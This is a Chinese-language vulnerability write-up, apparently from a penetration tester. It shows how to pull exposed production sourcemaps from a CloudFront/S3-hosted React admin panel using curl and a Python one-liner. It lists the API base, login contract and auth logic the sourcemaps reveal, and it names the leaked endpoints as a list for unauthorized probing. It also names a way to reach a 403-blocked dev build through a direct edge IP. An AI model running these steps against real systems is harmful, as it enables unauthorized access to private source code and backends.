# CRA 生产 sourcemap 匿名可下载 → 管理后台前端源码与 API 契约全量泄露

## 适用面
CRA/webpack 构建的 SPA（`/asset-manifest.json` + `/static/js/main.<hash>.js` + 各 chunk），生产构建未剥离 `.map`，静态托管在 CDN/对象存储（本例 CloudFront 边缘 + S3 源站，`server: AmazonS3`）。零账号、零 Cookie。

## 复现
```bash
B=https://<admin-host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 必须 --noproxy '*'，否则代理页会造出假 200/假 HTML

# 1) 构建清单（含全部 JS/CSS 资源路径与当前 hash）
curl -sS --noproxy '*' -A "$UA" -D - "$B/asset-manifest.json" -o manifest.json
# → 200, 12966B

# 2) 主包 map
curl -sS --noproxy '*' -A "$UA" -D - "$B/static/js/main.<hash>.js.map" -o main.js.map
# → 200, content-type: application/json, content-length: 685570, server: AmazonS3

# 3) 解析：sources/sourcesContent 全量内联原始源码
python3 -c "import json;m=json.load(open('main.js.map'));print(len(m['sources']),len(m['sourcesContent']))"
# → 128 128

# 4) chunk map 全量枚举（本例 59 个 map 全部 200）
curl -sS --noproxy '*' -A "$UA" "$B/static/js/4880.22f76333.chunk.js.map" -o c.js.map
# → 200 / 10572B
```

## 判据
① `.map` 返回 200 且 content-type 为 JSON（非 text/html）；② 首字节 `{` 且 `json.load` 成功；③ `sourcesContent` 非空、含业务路径（`services/`、`components/`、`Route/`）。
SPA catch-all 会把不存在的 `.map` 回落成 index.html（200 + text/html），只认 JSON 解析成功。

## 从源码里能直接拿什么
- 后端 API 根：`services/appService.js` 的 `baseURL`（本例 `https://<api-host>/api/`）
- 登录契约：`components/Login/index.jsx` → `POST /users/login/` body `{username,password}`
- 鉴权实现：`Route/PrivateRoute.jsx` 判 `localStorage.isAuthenticated` + `Bearer access_token`
- 全部 CMS API 路径（本例 22 类）→ 直接作为后续越权/未授权探测清单
本例源码中**未发现**硬编码凭据。

## 同一分发上的 dev 构建
`dev-<admin-host>` 的 `/static/js/main.<otherhash>.js.map` 同样 200（685570B），`baseURL` 指向 dev API 域；即使前置 CDN 对 dev 子域 403，也可用 CloudFront 残留 Alternate Domain + 直连边缘 IP 的手法取回该 build。

## 失败原因
- 不读 asset-manifest、写死旧 hash → 发版后 404；必须现取清单。
- 走系统代理 → 假 200 / 假 HTML，map 内容不可信。
- 只试 `main.js.map` 不枚举 chunk → 漏掉 lazy-chunk 里的接口与权限逻辑。